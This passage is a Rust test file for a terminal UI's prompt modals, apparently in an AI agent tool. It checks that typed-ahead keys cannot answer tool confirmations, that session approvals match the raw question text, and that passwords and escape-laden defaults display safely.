use super::*;
use crate::tui::modal::{CUSTOM_CHOICE_ROW, LOCKED_HINT, confirm_hint};

/// Keys a confirm ignores are still typing: five of them at 200 ms
/// spacing after the modal appears keep the gate armed, so a `y` at
/// 1.2 s (past the modal's own second) is dropped, and the same `y`
/// answers once a full idle second has passed since the last key.
#[test]
fn typing_a_confirm_ignores_keeps_the_hotkey_gate_armed() {
    let mut harness = Harness::standalone(80, 24);
    harness.clock.advance(10 * debug_timing::hotkey_idle());
    let asker = ask_on_a_thread(&mut harness, confirm_request(None));
    for _ in 0..5 {
        harness.clock.advance(Duration::from_millis(200));
        assert_eq!(harness.press(KeyCode::Char('x')), None);
    }
    harness.clock.advance(Duration::from_millis(200));
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        harness.app.prompts.len(),
        1,
        "a hotkey right after ignored typing answered the modal"
    );
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

#[test]
fn confirm_modal_hotkeys_answer_the_asking_thread() {
    for (key, expected) in [
        (KeyCode::Char('y'), PromptAnswer::Confirmed(true)),
        (KeyCode::Char('n'), PromptAnswer::Confirmed(false)),
        (KeyCode::Esc, PromptAnswer::Cancelled),
        (KeyCode::Enter, PromptAnswer::Confirmed(true)),
    ] {
        let mut harness = Harness::standalone(80, 24);
        let asker = ask_on_a_thread(&mut harness, confirm_request(None));
        // The gate counts from the modal's appearance.
        harness.clock.advance(debug_timing::hotkey_idle());
        assert_eq!(harness.press(key), None);
        assert_eq!(asker.join().unwrap().unwrap(), expected, "{key:?}");
        assert!(harness.app.prompts.is_empty());
    }
}

/// Enter on a tool's confirm answers no unless the tool itself asked
/// for a default of yes.
#[test]
fn enter_on_a_tool_confirm_answers_no_unless_the_tool_defaults_to_yes() {
    for (default, expected) in [
        (None, PromptAnswer::Confirmed(false)),
        (
            Some(serde_json::json!(false)),
            PromptAnswer::Confirmed(false),
        ),
        (Some(serde_json::json!(true)), PromptAnswer::Confirmed(true)),
    ] {
        let mut harness = Harness::standalone(80, 24);
        let req = PromptRequest {
            default: default.clone(),
            ..confirm_request(Some("fs_write"))
        };
        let asker = ask_on_a_thread(&mut harness, req);
        harness.clock.advance(debug_timing::hotkey_idle());
        assert_eq!(harness.press(KeyCode::Enter), None);
        assert_eq!(asker.join().unwrap().unwrap(), expected, "{default:?}");
    }
}

/// Keys typed ahead of a tool's confirm never answer it, Enter and the
/// yes hotkeys alike: neither one pressed before the question nor one
/// still arriving as it comes up. It waits for a key pressed after it
/// has been up for the idle second.
#[test]
fn keys_typed_before_a_tool_confirm_do_not_answer_it() {
    for key in [KeyCode::Enter, KeyCode::Char('y'), KeyCode::Char('a')] {
        let mut harness = Harness::standalone(80, 24);
        harness.clock.advance(10 * debug_timing::hotkey_idle());
        harness.press(KeyCode::Char('y'));
        let asker = ask_on_a_thread(&mut harness, confirm_request(Some("fs_write")));
        assert_eq!(harness.press(key), None);
        assert_eq!(harness.app.prompts.len(), 1, "{key:?} answered");
        harness.clock.advance(debug_timing::hotkey_idle());
        assert!(!asker.is_finished(), "{key:?}");
        assert_eq!(harness.press(KeyCode::Char('n')), None);
        assert_eq!(
            asker.join().unwrap().unwrap(),
            PromptAnswer::Confirmed(false),
            "{key:?}"
        );
    }
}

/// A user idle for longer than the gate who taps a hotkey just as the
/// modal comes up has not seen it: the gate counts from the modal's
/// appearance, so the tap is dropped and the same key answers once
/// the modal has been up for the hotkey gate. Esc stays exempt.
#[test]
fn a_hotkey_as_the_modal_appears_is_not_an_answer() {
    let mut harness = Harness::standalone(80, 24);
    harness.clock.advance(10 * debug_timing::hotkey_idle());
    let asker = ask_on_a_thread(&mut harness, confirm_request(None));
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        harness.app.prompts.len(),
        1,
        "the undrawn modal was answered"
    );
    assert!(!asker.is_finished());
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );

    let mut harness = Harness::standalone(80, 24);
    harness.clock.advance(10 * debug_timing::hotkey_idle());
    let asker = ask_on_a_thread(&mut harness, confirm_request(None));
    assert_eq!(harness.press(KeyCode::Esc), None);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

#[test]
fn a_hotkey_right_after_typing_is_not_an_answer() {
    let mut harness = Harness::standalone(80, 24);
    harness.type_text("draft");
    let asker = ask_on_a_thread(&mut harness, confirm_request(None));
    harness.clock.advance(Duration::from_millis(200));
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(harness.app.prompts.len(), 1);
    assert!(!asker.is_finished());
    // The dropped `y` was a keystroke too: the idle second counts
    // from it, not from the draft.
    harness.clock.advance(Duration::from_millis(800));
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(harness.app.prompts.len(), 1);
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
    assert_eq!(harness.app.composer_text(), "draft");
}

/// The gate holds for every modal kind and its answer key: the key
/// pressed before the question arrives is typing, the key one
/// millisecond short of the idle second is dropped (and re-arms a
/// hotkey's gate), and the key at the full second answers. A fresh
/// modal answered exactly at the second pins the boundary itself;
/// for the input field, characters typed inside that second do not
/// move it.
#[test]
fn checklist_8_typeahead_and_idle_gate_guard_the_modal() {
    type GateCase = (
        &'static str,
        fn() -> PromptRequest,
        &'static str,
        KeyCode,
        PromptAnswer,
    );
    let input_request = || PromptRequest::new(PromptAction::Input, "Name?", Origin::detached());
    let cases: [GateCase; 3] = [
        (
            "confirm",
            || confirm_request(None),
            "",
            KeyCode::Char('y'),
            PromptAnswer::Confirmed(true),
        ),
        (
            "input",
            input_request,
            "ab",
            KeyCode::Enter,
            PromptAnswer::Text("ab".to_string()),
        ),
        (
            "select",
            || list_request(PromptAction::Select, None),
            "",
            KeyCode::Char('1'),
            PromptAnswer::Selected("alpha".to_string()),
        ),
    ];
    for (kind, request, typed, key, expected) in cases {
        let mut harness = Harness::standalone(80, 24);
        harness.clock.advance(10 * debug_timing::hotkey_idle());
        assert_eq!(harness.press(key), None, "{kind}");
        let asker = ask_on_a_thread(&mut harness, request());
        harness.type_text(typed);
        assert_eq!(
            harness.app.prompts.len(),
            1,
            "{kind}: the early key answered"
        );
        assert!(!asker.is_finished(), "{kind}");
        harness
            .clock
            .advance(debug_timing::hotkey_idle() - Duration::from_millis(1));
        assert_eq!(harness.press(key), None);
        assert_eq!(
            harness.app.prompts.len(),
            1,
            "{kind}: answered a millisecond early"
        );
        assert!(!asker.is_finished(), "{kind}");
        harness.clock.advance(debug_timing::hotkey_idle());
        assert_eq!(harness.press(key), None);
        assert_eq!(asker.join().unwrap().unwrap(), expected, "{kind}");

        let mut harness = Harness::standalone(80, 24);
        harness.clock.advance(10 * debug_timing::hotkey_idle());
        let asker = ask_on_a_thread(&mut harness, request());
        harness.type_text(typed);
        harness.clock.advance(debug_timing::hotkey_idle());
        assert_eq!(harness.press(key), None);
        assert_eq!(
            asker.join().unwrap().unwrap(),
            expected,
            "{kind}: the full second did not answer"
        );
    }

    // A checkbox's Space is held to the same gate: typed ahead it
    // ticks nothing and re-arms, after the idle second it ticks.
    let mut harness = Harness::standalone(80, 24);
    harness.clock.advance(10 * debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char(' ')), None);
    let asker = ask_on_a_thread(&mut harness, list_request(PromptAction::Checkbox, None));
    assert_eq!(harness.press(KeyCode::Char(' ')), None);
    assert!(harness.draw().contains("[ ] alpha"));
    harness
        .clock
        .advance(debug_timing::hotkey_idle() - Duration::from_millis(1));
    assert_eq!(harness.press(KeyCode::Char(' ')), None);
    assert!(harness.draw().contains("[ ] alpha"));
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char(' ')), None);
    assert!(harness.draw().contains("[x] alpha"));
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Checked(vec!["alpha".to_string()])
    );
}

/// Answering one question re-arms the idle gate for the next queued
/// one: a `y` held down or pressed twice answers only the first.
#[test]
fn a_hotkey_right_after_answering_does_not_answer_the_next_queued_prompt() {
    let mut harness = Harness::standalone(80, 24);
    let first = ask_on_a_thread(&mut harness, confirm_request(None));
    let second = ask_on_a_thread(&mut harness, confirm_request(Some("fs_write")));
    assert_eq!(harness.app.prompts.len(), 2);

    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        first.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
    assert_eq!(harness.app.prompts.len(), 1);

    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(harness.app.prompts.len(), 1);
    assert!(!second.is_finished());

    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        second.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
    assert!(harness.app.prompts.is_empty());
}

/// Enter that submits a line is a keystroke for the idle gate: a confirm
/// raised by the turn just submitted is not answered by a repeated Enter.
#[test]
fn enter_right_after_submitting_does_not_answer_a_fresh_confirm() {
    let mut harness = Harness::standalone(80, 24);
    harness.type_text("call the tool");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert!(matches!(
        harness.press(KeyCode::Enter),
        Some(Command::Submit(..))
    ));
    let asker = ask_on_a_thread(&mut harness, confirm_request(None));
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(harness.app.prompts.len(), 1);
    assert!(!asker.is_finished());
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// A paste while a confirm is up has nowhere visible to go: the modal
/// has no field and the composer is hidden under it.
#[test]
fn a_paste_under_a_confirm_is_dropped() {
    let mut harness = Harness::standalone(80, 24);
    harness.type_text("draft");
    let asker = ask_on_a_thread(&mut harness, confirm_request(None));
    harness
        .app
        .handle_input(TermInput::Paste("pasted-p3x".to_string()));
    assert_eq!(harness.app.composer_text(), "draft");
    assert_eq!(harness.app.prompts.len(), 1);
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Esc);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// Enter tapped on an empty composer while the turn runs holds
/// nothing, but it is still a keystroke for the idle gate: a confirm
/// appearing right after one is not answered by the next tap of the
/// same key.
#[test]
fn enter_ignored_during_a_turn_still_arms_the_idle_gate_for_a_fresh_confirm() {
    let mut harness = Harness::standalone(80, 24);
    harness.type_text("call the tool");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert!(matches!(
        harness.press(KeyCode::Enter),
        Some(Command::Submit(..))
    ));
    harness.app.begin_turn("call the tool", false);
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);

    harness.clock.advance(Duration::from_millis(200));
    let asker = ask_on_a_thread(&mut harness, confirm_request(None));
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(harness.app.prompts.len(), 1);
    assert!(!asker.is_finished());

    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

#[test]
fn yes_for_this_session_answers_and_is_remembered_for_the_tool() {
    let mut harness = Harness::standalone(80, 24);
    let req = confirm_request(Some("fs_write"));
    assert_eq!(harness.app.prompt_memory.auto_answer(&req), None);
    let asker = ask_on_a_thread(&mut harness, req.clone());
    assert!(harness.draw().contains("fs_write asks:"));
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('a')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
    assert_eq!(harness.app.prompt_memory.auto_answer(&req), Some(true));
}

/// A tool confirm as the prompt channel builds it from a protocol line.
fn tool_line_confirm(tool: &str, question: &str) -> PromptRequest {
    let line = serde_json::json!({"coyote_prompt": {
        "id": "p-ysr", "action": "confirm", "question": question
    }})
    .to_string();
    crate::function::prompt_channel::parse_request(
        line.as_bytes(),
        tool,
        None,
        None,
        Origin::detached(),
    )
    .unwrap()
    .req
}

/// "Yes for this session" is kept for the bytes the tool sent: a line
/// that only displays like the approved one, because its escape is
/// spelled out as text, is asked again.
#[test]
fn yes_for_this_session_is_remembered_for_the_raw_question() {
    let mut harness = Harness::standalone(80, 24);
    let req = tool_line_confirm(
        "execute_command",
        "Run this command?\necho hi\u{1b}]0;x\u{7}",
    );
    let asker = ask_on_a_thread(&mut harness, req.clone());
    let rendered = harness.draw();
    assert!(rendered.contains("echo hi\\x1b]0;x\\x07"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('a')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );

    let lookalike = tool_line_confirm(
        "execute_command",
        "Run this command?\necho hi\\x1b]0;x\\x07",
    );
    assert_eq!(lookalike.question, req.question);
    assert_eq!(harness.app.prompt_memory.auto_answer(&lookalike), None);
    let again = tool_line_confirm(
        "execute_command",
        "Run this command?\necho hi\u{1b}]0;x\u{7}",
    );
    assert_eq!(harness.app.prompt_memory.auto_answer(&again), Some(true));
}

/// Enter on the field settles from the modal's appearance: the
/// answer is typed, so typing must not push the send out. Enter a
/// millisecond short of the second is dropped, more typing right
/// after does not re-arm it, and Enter at the second sends.
#[test]
fn an_input_modal_types_into_its_own_field_and_sends_it() {
    let mut harness = Harness::standalone(80, 24);
    harness.type_text("draft");
    let req = PromptRequest::new(PromptAction::Input, "Session name:", Origin::detached());
    let asker = ask_on_a_thread(&mut harness, req);
    harness.type_text("notes");
    let frame = harness.draw();
    assert_welcome_snapshot("input_modal_80x24", &frame);
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert!(!asker.is_finished());
    harness
        .clock
        .advance(debug_timing::hotkey_idle() - Duration::from_millis(1));
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert!(!asker.is_finished());
    harness.type_text(" two");
    harness.clock.advance(Duration::from_millis(1));
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text("notes two".to_string())
    );
    assert_eq!(harness.app.composer_text(), "draft");
}

/// A select lists its options under the question with the custom row
/// last; the arrows move the marker without the gate and Enter, once
/// idle, sends the marked option's text.
#[test]
fn a_select_modal_moves_its_marker_and_sends_the_row() {
    let mut harness = Harness::standalone(80, 24);
    let asker = ask_on_a_thread(
        &mut harness,
        list_request(PromptAction::Select, Some("ask")),
    );
    assert_eq!(harness.press(KeyCode::Down), None);
    let frame = harness.draw();
    assert_welcome_snapshot("select_modal_80x24", &frame);
    assert!(frame.contains("ask asks:"), "{frame}");
    let row = |needle: &str| frame.lines().position(|line| line.contains(needle));
    assert_eq!(
        row("ask asks:").map(|origin| origin + 1),
        row("Pick one q9d-s"),
        "{frame}"
    );
    assert!(frame.contains(CUSTOM_CHOICE_ROW), "{frame}");
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert!(!asker.is_finished());
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Selected("beta".to_string())
    );
    assert!(harness.app.prompts.is_empty());
}

/// A digit chooses the select's row outright; one past the options
/// does nothing, so a stray key cannot answer with the custom row.
#[test]
fn a_select_digit_chooses_the_row_outright() {
    let mut harness = Harness::standalone(80, 24);
    let asker = ask_on_a_thread(&mut harness, list_request(PromptAction::Select, None));
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('4')), None);
    assert!(!asker.is_finished());
    assert_eq!(harness.press(KeyCode::Char('3')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Selected("gamma".to_string())
    );
}

/// Enter on the custom row swaps the list for a text field, and the
/// field opens with a fresh gate: the Enter that typed the text
/// cannot send it until the gap passes. What is sent is a selection,
/// so the asker reads it like any other row.
#[test]
fn the_custom_row_of_a_select_opens_a_field_whose_text_is_the_selection() {
    let mut harness = Harness::standalone(80, 24);
    let asker = ask_on_a_thread(&mut harness, list_request(PromptAction::Select, None));
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('k')), None);
    for _ in 0..5 {
        assert_eq!(harness.press(KeyCode::Down), None);
    }
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        harness.app.key_context().modal,
        Some(ModalKind::Select {
            custom_field_open: true
        })
    );
    harness.type_text("delta");
    let frame = harness.draw();
    assert_welcome_snapshot("select_custom_field_80x24", &frame);
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert!(!asker.is_finished());
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Selected("delta".to_string())
    );
}

/// A checkbox ticks rows with Space and Enter sends the ticked
/// options in the list's order.
#[test]
fn a_checkbox_modal_ticks_rows_and_sends_them_in_order() {
    let mut harness = Harness::standalone(80, 24);
    let asker = ask_on_a_thread(&mut harness, list_request(PromptAction::Checkbox, None));
    assert_eq!(harness.press(KeyCode::Down), None);
    assert_eq!(harness.press(KeyCode::Down), None);
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char(' ')), None);
    assert_eq!(harness.press(KeyCode::Up), None);
    assert_eq!(harness.press(KeyCode::Up), None);
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char(' ')), None);
    let frame = harness.draw();
    assert_welcome_snapshot("checkbox_modal_80x24", &frame);
    assert!(frame.contains("[x] alpha"), "{frame}");
    assert!(frame.contains("[ ] beta"), "{frame}");
    assert!(!frame.contains(CUSTOM_CHOICE_ROW), "{frame}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Checked(["alpha", "gamma"].map(str::to_string).to_vec())
    );
}

/// A password's field shows a mask per character and sends the text
/// behind it.
#[test]
fn a_password_modal_masks_its_field() {
    let mut harness = Harness::standalone(80, 24);
    let req = PromptRequest::new(PromptAction::Password, "Token:", Origin::detached());
    let asker = ask_on_a_thread(&mut harness, req);
    harness.type_text("hunter2");
    let frame = harness.draw();
    assert_welcome_snapshot("password_modal_80x24", &frame);
    assert!(!frame.contains("hunter2"), "{frame}");
    assert!(frame.contains("*******"), "{frame}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text("hunter2".to_string())
    );
}

/// Enter on an empty password field sends the empty text, so an optional
/// secret such as an OpenAI-compatible API key can be left blank.
#[test]
fn an_empty_password_modal_sends_empty_text() {
    let mut harness = Harness::standalone(80, 24);
    let req = PromptRequest::new(
        PromptAction::Password,
        "API Key (optional):",
        Origin::detached(),
    );
    let asker = ask_on_a_thread(&mut harness, req);
    let frame = harness.draw();
    assert!(frame.contains("API Key (optional):"), "{frame}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text(String::new())
    );
}

/// A confirm's and a password's help ride along into the modal under
/// the question, the way an input's does.
#[test]
fn confirm_and_password_modals_draw_their_help_under_the_question() {
    let mut harness = Harness::standalone(80, 24);
    let req = PromptRequest {
        help: Some("Reinstalling overwrites every bundled macro.".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, "Continue?", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let frame = harness.draw();
    assert!(frame.contains("Continue?"), "{frame}");
    assert!(
        frame.contains("Reinstalling overwrites every bundled macro."),
        "{frame}"
    );
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Esc), None);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);

    let req = PromptRequest {
        help: Some("Stored encrypted in the vault.".to_string()),
        ..PromptRequest::new(PromptAction::Password, "Token:", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let frame = harness.draw();
    assert!(frame.contains("Token:"), "{frame}");
    assert!(frame.contains("Stored encrypted in the vault."), "{frame}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Esc), None);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// A help text broken over lines, with a blank line in it and a
/// trailing newline, keeps a row for each line under the question: no
/// row of the modal is left empty, and whitespace-only help adds none.
#[test]
fn a_modal_paints_no_empty_help_row() {
    let (reply, _answers) = mpsc::channel();
    let with_help = |help: &str| {
        PendingPrompt::new(
            0,
            PromptRequest {
                help: Some(help.to_string()),
                ..PromptRequest::new(PromptAction::Confirm, "Continue?", Origin::detached())
            },
            reply.clone(),
        )
    };
    let lines = with_help("Overwrites the macros.\n\nKeeps the roles.\n").question_lines(80);
    let texts: Vec<String> = lines.iter().map(Line::to_string).collect();
    assert_eq!(
        texts,
        ["Continue?", "Overwrites the macros.", "Keeps the roles."]
    );
    assert!(
        texts.iter().all(|text| !text.trim().is_empty()),
        "{texts:?}"
    );

    let lines = with_help("\n  \n").question_lines(80);
    let texts: Vec<String> = lines.iter().map(Line::to_string).collect();
    assert_eq!(texts, ["Continue?"]);
}

/// A two-line help, as a printed preview passes it, paints as two rows.
#[test]
fn a_two_line_help_paints_two_rows() {
    let (reply, _answers) = mpsc::channel();
    let prompt = PendingPrompt::new(
        0,
        PromptRequest {
            help: Some("Will dismiss 2 envoys:\n  alice\n".to_string()),
            ..PromptRequest::new(PromptAction::Confirm, "Dismiss?", Origin::detached())
        },
        reply,
    );
    let texts: Vec<String> = prompt
        .question_lines(80)
        .iter()
        .map(Line::to_string)
        .collect();
    assert_eq!(texts, ["Dismiss?", "Will dismiss 2 envoys:", "  alice"]);
}

/// An input's default sits dimmed in the empty field as a placeholder,
/// so Enter alone accepts it and typing replaces it; its help line
/// sits dimmed between the question and the field.
#[test]
fn an_input_modal_shows_its_default_as_a_placeholder_and_typing_replaces_it() {
    let mut harness = Harness::standalone(80, 24);
    let req = PromptRequest {
        default: Some(serde_json::json!("us-east-1")),
        help: Some("Where your secrets live (e.g. us-east-1, eu-west-2)".to_string()),
        ..PromptRequest::new(PromptAction::Input, "AWS region:", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let frame = harness.draw();
    assert_welcome_snapshot("prompt_modal_input_with_default_and_help", &frame);
    assert!(
        frame.contains("Where your secrets live (e.g. us-east-1, eu-west-2)"),
        "{frame}"
    );
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text("us-east-1".to_string())
    );

    let req = PromptRequest {
        default: Some(serde_json::json!("x")),
        ..PromptRequest::new(PromptAction::Input, "Letter:", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    harness.type_text("yz");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text("yz".to_string())
    );
}

/// The question's field follows the theme as the composer does: its
/// placeholder is drawn faded and its selection on the selection
/// background.
#[test]
fn an_input_field_draws_its_placeholder_and_selection_in_the_theme() {
    let mut harness = Harness::standalone(80, 24);
    harness.app.set_no_color(false);
    let req = PromptRequest {
        default: Some(serde_json::json!("us-east-1")),
        ..PromptRequest::new(PromptAction::Input, "AWS region:", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    harness.draw();
    let cell_of = |harness: &Harness, needle: &str| {
        let row = super::mouse_and_copy::row_with(harness, needle);
        let buffer = harness.terminal.backend().buffer();
        let symbols: Vec<&str> = (0..buffer.area.width)
            .map(|x| buffer[(x, row)].symbol())
            .collect();
        let column = (0..symbols.len())
            .find(|&x| symbols[x..].concat().starts_with(needle))
            .unwrap();
        (u16::try_from(column).unwrap(), row)
    };
    let placeholder = cell_of(&harness, "us-east-1");
    assert_eq!(
        harness.terminal.backend().buffer()[placeholder].fg,
        harness.app.theme.faded.fg.unwrap()
    );
    assert!(
        harness.terminal.backend().buffer()[placeholder]
            .modifier
            .contains(ratatui::style::Modifier::DIM),
        "the default is not dimmed"
    );

    harness.type_text("alpha beta");
    // Selected towards the end, so the cursor sits past the selection
    // rather than drawing over its first cell.
    for _ in 0.."beta".len() {
        harness.press(KeyCode::Left);
    }
    for _ in 0.."beta".len() {
        harness
            .app
            .handle_key(KeyEvent::new(KeyCode::Right, KeyModifiers::SHIFT));
    }
    harness.draw();
    let (x, y) = cell_of(&harness, "alpha beta");
    let selection = harness.app.theme.selection.bg.unwrap();
    let buffer = harness.terminal.backend().buffer();
    let selected: String = (x..x + 10)
        .filter(|&x| buffer[(x, y)].bg == selection)
        .map(|x| buffer[(x, y)].symbol())
        .collect();
    assert_eq!(selected, "beta");
    // The first Esc only drops the selection; the typed answer stays.
    assert_eq!(harness.press(KeyCode::Esc), None);
    let frame = harness.draw();
    assert!(frame.contains("alpha beta"), "{frame}");
    let (x, y) = cell_of(&harness, "alpha beta");
    let buffer = harness.terminal.backend().buffer();
    assert!(
        (x..x + 10).all(|x| buffer[(x, y)].bg != selection),
        "the selection is still drawn"
    );
    assert_eq!(harness.press(KeyCode::Esc), None);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// A default that is not a string (a number, say) is still offered:
/// rendered as text in the field and sent back on a bare Enter.
#[test]
fn an_input_modal_offers_a_numeric_default_as_text() {
    let mut harness = Harness::standalone(80, 24);
    let req = PromptRequest {
        default: Some(serde_json::json!(1000)),
        ..PromptRequest::new(PromptAction::Input, "Chunk size:", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let frame = harness.draw();
    assert!(frame.contains("1000"), "{frame}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text("1000".to_string())
    );
}

/// A default carrying a terminal escape is drawn without it, yet a
/// bare Enter still sends the default exactly as the tool gave it.
#[test]
fn an_input_modal_draws_its_default_without_escapes() {
    let mut harness = Harness::standalone(80, 24);
    let raw = "\x1b]0;title\x07keep-me";
    let req = PromptRequest {
        default: Some(serde_json::json!(raw)),
        ..PromptRequest::new(PromptAction::Input, "Name:", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let frame = harness.draw();
    assert!(frame.contains("keep-me"), "{frame}");
    assert!(!frame.contains('\x1b'), "{frame:?}");
    assert!(!frame.contains("title"), "{frame:?}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text(raw.to_string())
    );
}

/// A closed select lists only its options: the marker stops at the
/// last one and Enter there sends it rather than opening a field.
#[test]
fn a_closed_select_modal_has_no_custom_row() {
    let mut harness = Harness::standalone(80, 24);
    let req = PromptRequest {
        closed: true,
        ..list_request(PromptAction::Select, None)
    };
    let asker = ask_on_a_thread(&mut harness, req);
    for _ in 0..5 {
        assert_eq!(harness.press(KeyCode::Down), None);
    }
    let frame = harness.draw();
    assert_welcome_snapshot("prompt_modal_closed_select_no_custom_row", &frame);
    assert!(!frame.contains(CUSTOM_CHOICE_ROW), "{frame}");
    assert_eq!(harness.app.prompts.front().unwrap().list_len(), 3);
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Selected("gamma".to_string())
    );
    assert!(harness.app.prompts.is_empty());
}

/// A closed select with nothing to offer cannot be answered: Enter
/// cancels it instead of opening a custom field.
#[test]
fn an_empty_closed_select_modal_is_cancelled_on_enter() {
    let mut harness = Harness::standalone(80, 24);
    let req = PromptRequest {
        closed: true,
        options: Vec::new(),
        ..list_request(PromptAction::Select, None)
    };
    let asker = ask_on_a_thread(&mut harness, req);
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
    assert!(harness.app.prompts.is_empty());
}

/// A list taller than the rows it gets scrolls to keep the marker in
/// view; the question keeps at least its one row.
#[test]
fn a_long_select_windows_its_rows_around_the_marker() {
    let mut harness = Harness::standalone(60, 14);
    let req = PromptRequest {
        options: (1..=20).map(|n| format!("option {n:02}")).collect(),
        ..PromptRequest::new(PromptAction::Select, "Pick one q9d-s", Origin::detached())
    };
    let _asker = ask_on_a_thread(&mut harness, req);
    let top = harness.draw();
    assert!(top.contains("> option 01"), "{top}");
    assert!(!top.contains("option 20"), "{top}");
    for _ in 0..19 {
